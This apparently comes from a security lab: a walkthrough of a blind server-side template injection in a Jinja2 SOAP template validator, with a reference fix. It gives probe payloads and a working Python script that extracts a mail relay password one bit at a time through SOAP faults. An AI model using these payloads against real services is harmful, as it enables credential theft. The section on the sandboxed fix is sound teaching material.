# Walkthrough: SOAP template validation faults (SOAP-04)

**Engine:** Jinja2 3.1.6 on Python 3.12 (worker `api-soap-validate`) · **Account:** `priya.raman` ·
**API:** SOAP 1.1, `http://127.0.0.1:8580/soap/TemplateService`

## 1. Validate a template

Sign in as `priya.raman` and copy the key from **My account → API access**. `ValidateTemplate` *checks that a
workflow notification template renders with a sample approval request*; the WSDL lists the variables, from
`request.number` to `tenant.name` and `tenant.support_email`.

```bash
curl -s http://127.0.0.1:8580/soap/TemplateService \
  -H 'Content-Type: text/xml; charset=utf-8' \
  -H 'SOAPAction: "urn:nexaflow:templates#ValidateTemplate"' \
  -H 'X-API-Key: <your key from /account>' \
  --data-binary @- <<'EOF'
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/" xmlns:t="urn:nexaflow:templates">
  <soap:Body>
    <t:ValidateTemplate>
      <subject>Approval needed: {{ request.number }}</subject>
      <body>Hello {{ approver.full_name }}, {{ request.number }} needs your approval.</body>
    </t:ValidateTemplate>
  </soap:Body>
</soap:Envelope>
EOF
```

```xml
<?xml version="1.0" encoding="utf-8"?>
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/"><soap:Body><tns:ValidateTemplateResponse xmlns:tns="urn:nexaflow:templates"><valid>true</valid></tns:ValidateTemplateResponse></soap:Body></soap:Envelope>
```

A broken template (`{{ request.number `) gets a fault instead:

```xml
<?xml version="1.0" encoding="utf-8"?>
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/"><soap:Body><soap:Fault><faultcode>soap:Client</faultcode><faultstring xml:lang="en">The template is not valid.</faultstring><detail><nf:error xmlns:nf="urn:nexaflow:faults"><nf:code>invalid_template</nf:code></nf:error></detail></soap:Fault></soap:Body></soap:Envelope>
```

The rendered text never comes back. Two answers are enough, though.

## 2. Make the fault answer a question

`{{ 1/0 }}` is valid syntax but fails when it is rendered. Put it inside a condition:

| body | answer |
|---|---|
| `{% if 7*7 == 49 %}{{ 1/0 }}{% endif %}` | fault: *The template is not valid.* |
| `{% if 7*7 == 50 %}{{ 1/0 }}{% endif %}` | `<valid>true</valid>` |
| `{{ tenant.mail_relay.host }}` | `<valid>true</valid>` |
| `{% if tenant.mail_relay.password\|length == 8 %}{{ 1/0 }}{% endif %}` | fault |

Each was sent with the request of step 1, the body replaced. The template is evaluated (Jinja2), a fault means
*yes*, and the tenant object knows the mail relay, whose password has 8 characters.

## 3. Extract the password

The password uses `a–z` and `0–9`: 36 characters, so each character's position in that alphabet fits in 6 bits.
For every character, ask 6 questions of the form *is the character one of those whose index has bit n set?*, 48
requests in all. `extract.py`:

```python
import os, string, urllib.request, urllib.error

URL = os.environ["NF_URL"] + "/soap/TemplateService"
KEY = os.environ["NF_KEY"]
ALPHABET = string.ascii_lowercase + string.digits
ENVELOPE = """<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/" xmlns:t="urn:nexaflow:templates">
  <soap:Body><t:ValidateTemplate><body>{body}</body></t:ValidateTemplate></soap:Body>
</soap:Envelope>"""


def fails(body: str) -> bool:
    """True when the service answers with a fault (the template raised an error)."""
    req = urllib.request.Request(URL, data=ENVELOPE.format(body=body).encode(), headers={
        "Content-Type": "text/xml; charset=utf-8", "X-API-Key": KEY,
        "SOAPAction": '"urn:nexaflow:templates#ValidateTemplate"'})
    try:
        urllib.request.urlopen(req)
        return False
    except urllib.error.HTTPError as exc:
        return exc.code == 500


password = ""
for i in range(8):
    index = 0
    for bit in range(6):        # 36 characters fit in 6 bits: ask one bit of the character's index at a time
        chars = "".join(c for n, c in enumerate(ALPHABET) if n >> bit & 1)
        if fails("{%% if tenant.mail_relay.password[%d] in '%s' %%}{{ 1/0 }}{%% endif %%}" % (i, chars)):
            index |= 1 << bit
    password += ALPHABET[index]
print(password)
```

```bash
NF_URL=http://127.0.0.1:8580 NF_KEY='<your key from /account>' python3 extract.py
```

```
06bxtyhi
```

Submit the password on the lab page: *Correct. The relay password was extracted blind: the lab is solved.* The
password changes with every reset.

## 4. Why it works

NexaFlow sends the subject and the body to the validation service with a sample request, approver and workflow.
`vulnerable_validate()` renders both with an unsandboxed `Environment()` and a context holding `TenantSettings`,
whose `mail_relay` carries the relay's host, username and password. Only *valid* or *invalid* leaves the
service, but conditions are evaluated, and whether rendering raises depends on them: the SOAP fault is the
output.

## 5. The fix

Switch to the patched build and repeat the questions:

| body | answer |
|---|---|
| `{% if 7*7 == 50 %}{{ 1/0 }}{% endif %}` | `<valid>true</valid>` |
| `{% if tenant.mail_relay.password[0] in 'abcdefghijklmnopqr' %}{{ 1/0 }}{% endif %}` | fault |
| `{% if tenant.mail_relay.password[0] in 'stuvwxyz0123456789' %}{{ 1/0 }}{% endif %}` | fault |

Every question about the password gets the same answer: `secure_validate()` renders in
`ImmutableSandboxedEnvironment` with plain data, and `tenant` is a dictionary of the name and the support
address. There is no `mail_relay` to ask about. Real templates validate as before.
